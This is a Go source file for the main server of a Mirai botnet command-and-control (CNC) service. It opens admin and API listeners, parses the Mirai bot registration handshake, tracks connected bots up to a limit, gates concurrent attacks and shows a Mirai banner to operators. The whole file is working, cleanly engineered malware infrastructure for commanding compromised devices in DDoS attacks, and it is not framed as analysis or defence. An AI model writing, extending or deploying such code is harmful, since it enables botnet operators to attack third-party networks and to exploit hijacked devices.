package main

import (
	"bufio"
	"bytes"
	"context"
	"errors"
	"flag"
	"fmt"
	"io"
	"log"
	"net"
	"os"
	"os/signal"
	"sync"
	"syscall"
	"time"
)

// Server wires the configuration, database, bot list and connection handlers
// together. All state is owned by the server, which makes the handlers easy to
// exercise from tests.
type Server struct {
	cfg     *Config
	db      *Database
	clients *ClientList
	gate    *AttackGate
	conns   *connSet
	wg      sync.WaitGroup

	adminSlots chan struct{}
	apiSlots   chan struct{}

	promptOnce sync.Once
	prompt     string

	logger *log.Logger
}

func main() {
	log.SetFlags(log.LstdFlags | log.LUTC)

	cfg, err := LoadConfig(os.Args[1:], os.Getenv)
	if err != nil {
		if errors.Is(err, flag.ErrHelp) {
			fmt.Fprint(os.Stdout, Usage())
			os.Exit(0)
		}
		fmt.Fprintln(os.Stderr, "configuration error:", err)
		os.Exit(2)
	}

	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()

	if cfg.InitSchema {
		if err := InitSchema(ctx, cfg, cfg.SchemaFile); err != nil {
			log.Printf("schema initialization failed: %v", err)
			os.Exit(1)
		}
		log.Printf("schema applied from %s", cfg.SchemaFile)
		return
	}

	db, err := OpenDatabase(ctx, cfg)
	if err != nil {
		log.Printf("database unavailable: %v", err)
		os.Exit(1)
	}
	defer func() {
		if err := db.Close(); err != nil {
			log.Printf("database close: %v", err)
		}
	}()

	srv := NewServer(cfg, db)
	log.Printf("starting CNC: %s", cfg)
	if err := srv.Run(ctx); err != nil {
		log.Printf("server error: %v", err)
		os.Exit(1)
	}
	log.Printf("CNC stopped")
}

func NewServer(cfg *Config, db *Database) *Server {
	logger := log.Default()
	return &Server{
		cfg:        cfg,
		db:         db,
		clients:    NewClientList(cfg.MaxBots),
		gate:       NewAttackGate(cfg.MaxConcurrentAttacks),
		conns:      newConnSet(cfg.MaxBots + cfg.MaxAdminConns + cfg.MaxAPIConns + 1024),
		adminSlots: make(chan struct{}, cfg.MaxAdminConns),
		apiSlots:   make(chan struct{}, cfg.MaxAPIConns),
		logger:     logger,
	}
}

// Run starts both listeners and blocks until the context is cancelled, a
// listener fails, or shutdown completes. Every accepted connection is tracked
// and closed on shutdown so handler goroutines cannot leak.
func (s *Server) Run(ctx context.Context) error {
	adminLn, err := net.Listen("tcp", s.cfg.AdminListen)
	if err != nil {
		return fmt.Errorf("listen admin on %s: %w", s.cfg.AdminListen, err)
	}
	apiLn, err := net.Listen("tcp", s.cfg.APIListen)
	if err != nil {
		_ = adminLn.Close()
		return fmt.Errorf("listen API on %s: %w", s.cfg.APIListen, err)
	}
	defer func() { _ = adminLn.Close() }()
	defer func() { _ = apiLn.Close() }()

	s.logger.Printf("admin listening on %s", adminLn.Addr())
	s.logger.Printf("API listening on %s", apiLn.Addr())

	errCh := make(chan error, 2)
	var acceptWG sync.WaitGroup
	acceptWG.Add(2)
	go func() {
		defer acceptWG.Done()
		errCh <- s.acceptLoop(ctx, adminLn, s.handleCNCConn)
	}()
	go func() {
		defer acceptWG.Done()
		errCh <- s.acceptLoop(ctx, apiLn, s.handleAPIConn)
	}()

	var runErr error
	select {
	case <-ctx.Done():
	case runErr = <-errCh:
	}

	_ = adminLn.Close()
	_ = apiLn.Close()
	s.conns.CloseAll()
	acceptWG.Wait()
	s.wg.Wait()
	s.clients.Close()
	return runErr
}

type connSet struct {
	mu  sync.Mutex
	m   map[net.Conn]struct{}
	max int
}

func newConnSet(max int) *connSet {
	return &connSet{m: make(map[net.Conn]struct{}), max: max}
}

func (s *connSet) Add(c net.Conn) bool {
	s.mu.Lock()
	defer s.mu.Unlock()
	if s.max > 0 && len(s.m) >= s.max {
		return false
	}
	s.m[c] = struct{}{}
	return true
}

func (s *connSet) Remove(c net.Conn) {
	s.mu.Lock()
	delete(s.m, c)
	s.mu.Unlock()
}

func (s *connSet) CloseAll() {
	s.mu.Lock()
	conns := make([]net.Conn, 0, len(s.m))
	for c := range s.m {
		conns = append(conns, c)
	}
	s.m = make(map[net.Conn]struct{})
	s.mu.Unlock()
	for _, c := range conns {
		_ = c.Close()
	}
}

func (s *connSet) Len() int {
	s.mu.Lock()
	defer s.mu.Unlock()
	return len(s.m)
}

// acceptLoop accepts connections until the listener is closed or ctx is
// cancelled. Transient accept errors are retried with bounded exponential
// backoff instead of spinning in a tight loop.
func (s *Server) acceptLoop(ctx context.Context, ln net.Listener, handle func(net.Conn)) error {
	var backoff time.Duration
	for {
		conn, err := ln.Accept()
		if err != nil {
			if errors.Is(err, net.ErrClosed) {
				return nil
			}
			select {
			case <-ctx.Done():
				return nil
			default:
			}
			var ne net.Error
			if errors.As(err, &ne) && ne.Temporary() {
				if backoff == 0 {
					backoff = 5 * time.Millisecond
				} else {
					backoff *= 2
					if backoff > time.Second {
						backoff = time.Second
					}
				}
				timer := time.NewTimer(backoff)
				select {
				case <-ctx.Done():
					timer.Stop()
					return nil
				case <-timer.C:
				}
				continue
			}
			return fmt.Errorf("accept: %w", err)
		}
		backoff = 0
		if !s.conns.Add(conn) {
			_ = conn.Close()
			continue
		}
		s.wg.Add(1)
		go func() {
			defer s.wg.Done()
			defer s.conns.Remove(conn)
			defer func() { _ = conn.Close() }()
			defer func() {
				if r := recover(); r != nil {
					s.logger.Printf("panic recovered in connection handler: %v", r)
				}
			}()
			handle(conn)
		}()
	}
}

// handleCNCConn handles connections arriving on the admin/bot listener. The
// first four bytes decide whether the peer is a bot (0x000000<version>) or an
// admin. Admin bytes that were consumed while classifying are replayed to the
// admin line reader so pipelined clients are not broken.
func (s *Server) handleCNCConn(conn net.Conn) {
	if err := conn.SetReadDeadline(time.Now().Add(s.cfg.HandshakeTimeout)); err != nil {
		return
	}
	r := bufio.NewReaderSize(conn, 4096)
	hello, err := readBotHello(r)
	if err != nil {
		return
	}
	if !hello.IsBot {
		select {
		case s.adminSlots <- struct{}{}:
			defer func() { <-s.adminSlots }()
		default:
			_ = s.writeAll(conn, []byte("\033[31mToo many admin sessions, try again later\033[0m\r\n"))
			return
		}
		reader := bufio.NewReaderSize(io.MultiReader(bytes.NewReader(hello.Raw[:]), r), 4096)
		NewAdmin(s, conn, reader).Handle()
		return
	}

	bot, err := NewBot(conn, hello.Version, hello.Source, s.cfg.WriteTimeout)
	if err != nil {
		return
	}
	if !s.clients.AddClient(bot) {
		s.logger.Printf("bot rejected: connected bot limit reached (%d)", s.cfg.MaxBots)
		return
	}
	defer s.clients.DelClient(bot)
	bot.Handle(s.cfg.BotIdleTimeout)
}

func (s *Server) handleAPIConn(conn net.Conn) {
	select {
	case s.apiSlots <- struct{}{}:
		defer func() { <-s.apiSlots }()
	default:
		_ = s.writeAll(conn, []byte("ERR|Too many API connections\r\n"))
		return
	}
	NewApi(s, conn).Handle()
}

func (s *Server) writeAll(conn net.Conn, b []byte) error {
	if err := conn.SetWriteDeadline(time.Now().Add(s.cfg.WriteTimeout)); err != nil {
		return err
	}
	return writeFull(conn, b)
}

func writeFull(w io.Writer, b []byte) error {
	for len(b) > 0 {
		n, err := w.Write(b)
		if err != nil {
			return err
		}
		if n <= 0 {
			return io.ErrShortWrite
		}
		b = b[n:]
	}
	return nil
}

func (s *Server) promptText() string {
	s.promptOnce.Do(func() {
		data, err := os.ReadFile(s.cfg.PromptFile)
		if err != nil {
			s.logger.Printf("prompt file %q not usable (%v); using built-in banner", s.cfg.PromptFile, err)
			s.prompt = MiraiPrompt
			return
		}
		const maxPromptBytes = 256 * 1024
		if len(data) > maxPromptBytes {
			data = data[:maxPromptBytes]
		}
		s.prompt = string(data)
	})
	return s.prompt
}

// botHello is the parsed registration frame. Raw always holds the first four
// bytes read from the connection so non-bot bytes can be replayed.
type botHello struct {
	IsBot   bool
	Version byte
	Source  string
	Raw     [4]byte
}

// readBotHello parses the Mirai registration frame:
//
//	0x00 0x00 0x00 <version> <sourceLen> <source...>
//
// The four-byte prefix is kept in Raw. A peer whose prefix is not
// 0x000000<nonzero version> is classified as an admin connection and no
// further bytes are consumed.
func readBotHello(r io.Reader) (botHello, error) {
	var h botHello
	if _, err := io.ReadFull(r, h.Raw[:]); err != nil {
		return h, err
	}
	if h.Raw[0] != 0x00 || h.Raw[1] != 0x00 || h.Raw[2] != 0x00 || h.Raw[3] == 0 {
		return h, nil
	}
	h.IsBot = true
	h.Version = h.Raw[3]
	var n [1]byte
	if _, err := io.ReadFull(r, n[:]); err != nil {
		return h, err
	}
	if n[0] > 0 {
		src := make([]byte, int(n[0]))
		if _, err := io.ReadFull(r, src); err != nil {
			return h, err
		}
		// The source label is echoed in the admin terminal and logs. Reject
		// control bytes so a malicious bot cannot inject terminal escapes.
		for _, b := range src {
			if b < 0x20 || b == 0x7f {
				return h, errors.New("bot source contains control characters")
			}
		}
		h.Source = string(src)
	}
	return h, nil
}

// readProtocolLine reads one newline- or NUL-terminated API line. CR and TAB
// are ignored for compatibility with the original CNC. Oversized lines are
// rejected instead of truncating them into a different command.
func readProtocolLine(r *bufio.Reader, maxLen int) (string, error) {
	var b []byte
	for {
		c, err := r.ReadByte()
		if err != nil {
			return "", err
		}
		switch c {
		case '\n', 0x00:
			return string(b), nil
		case '\r', '\t':
			continue
		default:
			if len(b) >= maxLen {
				return "", errLineTooLong
			}
			b = append(b, c)
		}
	}
}

var errLineTooLong = errors.New("line exceeds maximum length")

func netshift(prefix uint32, netmask uint8) uint32 {
	if netmask == 0 {
		return 0
	}
	if netmask >= 32 {
		return prefix
	}
	return prefix >> (32 - netmask)
}
